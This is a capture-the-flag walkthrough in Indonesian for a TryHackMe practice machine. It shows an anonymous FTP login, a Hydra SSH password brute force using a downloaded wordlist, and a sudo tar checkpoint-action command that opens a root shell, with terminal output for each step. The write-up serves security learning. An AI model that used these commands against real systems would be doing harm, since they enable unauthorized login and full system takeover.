# Bounty Hacker
Kamu banyak bicara tentang menjadi hacker paling elit di tata surya. Buktikan dan klaim hakmu untuk status Elite Bounty Hacker!
## Deskripsi
Kamu terus-menerus memamerkan keahlian hacking elitmu di bar, dan beberapa Pemburu Hadiah memutuskan untuk menantang klaimmu! Buktikan bahwa statusmu lebih dari sekadar beberapa gelas minuman di bar. Aku merasakan paprika dan daging sapi dalam masa depanmu! 
## Recon
Kita cek terlbih dahulu port mana saja yang terbuka
```bash

```
Awal awal, saya melakukan pencarian pada httpnya tetapi karena tidak ada tanda-tanda saya lanjut ke port lain yaitu ftp. Saya mencoba login pada ftp dengan Anonymous karena masih tidak punya kredensial apapun dan berhasil menemukan dua buah file txt dan langsung mendownloadnya:
```bash
root@ip-10-201-103-8:~# ftp 10.10.48.46
Connected to 10.10.48.46.
220 (vsFTPd 3.0.5)
Name (10.10.48.46:root): Anonymous
230 Login successful.
Remote system type is UNIX.
Using binary mode to transfer files.

ftp> ls
200 PORT command successful. Consider using PASV.
150 Here comes the directory listing.
-rw-rw-r--    1 ftp      ftp           418 Jun 07  2020 locks.txt
-rw-rw-r--    1 ftp      ftp            68 Jun 07  2020 task.txt
226 Directory send OK.

ftp> mget *.txt
mget locks.txt? 
200 PORT command successful. Consider using PASV.
150 Opening BINARY mode data connection for locks.txt (418 bytes).
226 Transfer complete.
418 bytes received in 0.00 secs (534.2973 kB/s)

mget task.txt? 
200 PORT command successful. Consider using PASV.
150 Opening BINARY mode data connection for task.txt (68 bytes).
226 Transfer complete.
68 bytes received in 0.00 secs (885.4166 kB/s)

ftp> exit
```
## Pwned
Lalu saya cek kedua file tersebut mungkin isinya merupakan kredensial login ssh. Jadi langsung saja saya brute force ssh nya menggunakan hydraa
```bash
hydra -l lin -P locks.txt ssh://10.10.48.46
```
Setelah mendapatkan passwordnya kita langsung saja login ke sshnya, dan dapat flag user.
## Privilage Escalation
Lalu kita lanjutkan untuk melakukan privilage escalation, step pertama adalah dengan mengecek sudo -l
```bash
lin@ip-10-10-48-46:~/Desktop$ sudo -l
[sudo] password for lin: 
Matching Defaults entries for lin on ip-10-10-48-46:
    env_reset, mail_badpass,
    secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin\:/snap/bin

User lin may run the following commands on ip-10-10-48-46:
    (root) /bin/tar
```
Nah disini kita di izinkan menjalankan root ketika menjalankan /bin/tar lewat sudo, Ketika saya cari dari [GFO](https://gtfobins.github.io/gtfobins/tar/) ada eksploitnya. Kita langsung saja menggunakan eksploitnya `tar -cf /dev/null /dev/null --checkpoint=1 --checkpoint-action=exec=/bin/sh`.
```bash
lin@ip-10-10-48-46:~/Desktop$ sudo tar -cf /dev/null /dev/null --checkpoint=1 --checkpoint-action=exec=/bin/sh
tar: Removing leading `/' from member names

# id 
uid=0(root) gid=0(root) groups=0(root)

# ls /root
root.txt  snap

# cat /root/root.txt
THM{REDACTED}
```